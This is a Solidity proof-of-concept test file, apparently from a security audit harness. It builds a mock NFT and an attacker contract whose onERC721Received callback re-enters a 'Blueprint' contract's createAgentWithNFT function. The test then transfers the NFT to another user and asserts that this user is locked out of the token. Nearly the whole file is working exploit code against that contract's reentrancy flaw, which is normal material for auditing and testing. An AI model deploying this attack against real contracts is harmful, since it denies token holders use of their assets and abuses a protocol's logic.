// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IBlueprint_434_L09_r1 {
    function setNFTContractAddress(address) external;
    function createAgentWithNFT(
        bytes32 projectId,
        string calldata base64Proposal,
        address privateWorkerAddress,
        string calldata serverURL,
        uint256 tokenId
    ) external returns (bytes32 requestID);
}

interface IERC721Receiver_434_L09_r1 {
    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4);
}

contract MaliciousNFT_434_L09_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 tokenId) external {
        ownerOf[tokenId] = to;
    }

    function safeTransferFrom(address from, address to, uint256 tokenId) external {
        require(ownerOf[tokenId] == from, "not owner");
        ownerOf[tokenId] = to;
        if (to.code.length > 0) {
            IERC721Receiver_434_L09_r1(to).onERC721Received(msg.sender, from, tokenId, "");
        }
    }

    function transferFrom(address from, address to, uint256 tokenId) external {
        require(ownerOf[tokenId] == from, "not owner");
        ownerOf[tokenId] = to;
    }
}

contract AttackerReceiver_434_L09_r1 is IERC721Receiver_434_L09_r1 {
    IBlueprint_434_L09_r1 public immutable blueprint;
    bytes32 public projectId;
    string public base64Proposal;
    string public serverURL;
    uint256 public tokenId;
    bool public reentered;

    constructor(address _blueprint) {
        blueprint = IBlueprint_434_L09_r1(_blueprint);
    }

    function setParams(bytes32 _projectId, string memory _base64Proposal, string memory _serverURL, uint256 _tokenId)
        external
    {
        projectId = _projectId;
        base64Proposal = _base64Proposal;
        serverURL = _serverURL;
        tokenId = _tokenId;
    }

    function onERC721Received(address, address, uint256 _tokenId, bytes calldata) external override returns (bytes4) {
        if (!reentered && _tokenId == tokenId) {
            reentered = true;
            blueprint.createAgentWithNFT(projectId, base64Proposal, address(0), serverURL, tokenId);
        }
        return IERC721Receiver_434_L09_r1.onERC721Received.selector;
    }

    function transferNFT(address nft, address to, uint256 _tokenId) external {
        MaliciousNFT_434_L09_r1(nft).transferFrom(address(this), to, _tokenId);
    }
}

contract Exploit_434_L09_r1 is ExhibitHarness {
    MaliciousNFT_434_L09_r1 internal nft;
    AttackerReceiver_434_L09_r1 internal attacker;
    address internal alice;
    address internal bob;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupNFT();
        bool okBefore = _beforeProbe();
        assertTrue(okBefore, "before probe failed");
        _attack();
        bool okAfter = _afterProbe();
        assertFalse(okAfter, "Bob should be blocked from using the token");
    }

    function _setupNFT() internal {
        nft = new MaliciousNFT_434_L09_r1();
        IBlueprint_434_L09_r1(address(blueprint)).setNFTContractAddress(address(nft));

        alice = address(0xA11CE1);
        bob = address(0xB0B);
        nft.mint(alice, 123);
        nft.mint(bob, 456);

        attacker = new AttackerReceiver_434_L09_r1(address(blueprint));
        _attacker(address(attacker));
        _victim(alice);
        _victim(bob);
        _protocol(address(blueprint));
    }

    function _beforeProbe() internal returns (bool) {
        bytes32 pid = keccak256(abi.encode("before", block.timestamp));
        bytes memory data = abi.encodeWithSelector(
            IBlueprint_434_L09_r1.createAgentWithNFT.selector, pid, "proposal", address(0), "url", 456
        );
        vm.prank(bob);
        return _probe("createAgentWithNFT", address(blueprint), data);
    }

    function _attack() internal {
        attacker.setParams(keccak256(abi.encode("attack", block.timestamp)), "proposal", "url", 123);
        vm.prank(alice);
        nft.safeTransferFrom(alice, address(attacker), 123);
        assertTrue(attacker.reentered(), "reentrancy did not occur");
        attacker.transferNFT(address(nft), bob, 123);
    }

    function _afterProbe() internal returns (bool) {
        bytes32 pid = keccak256(abi.encode("after", block.timestamp));
        bytes memory data = abi.encodeWithSelector(
            IBlueprint_434_L09_r1.createAgentWithNFT.selector, pid, "proposal", address(0), "url", 123
        );
        vm.prank(bob);
        return _probe("createAgentWithNFT", address(blueprint), data);
    }
}
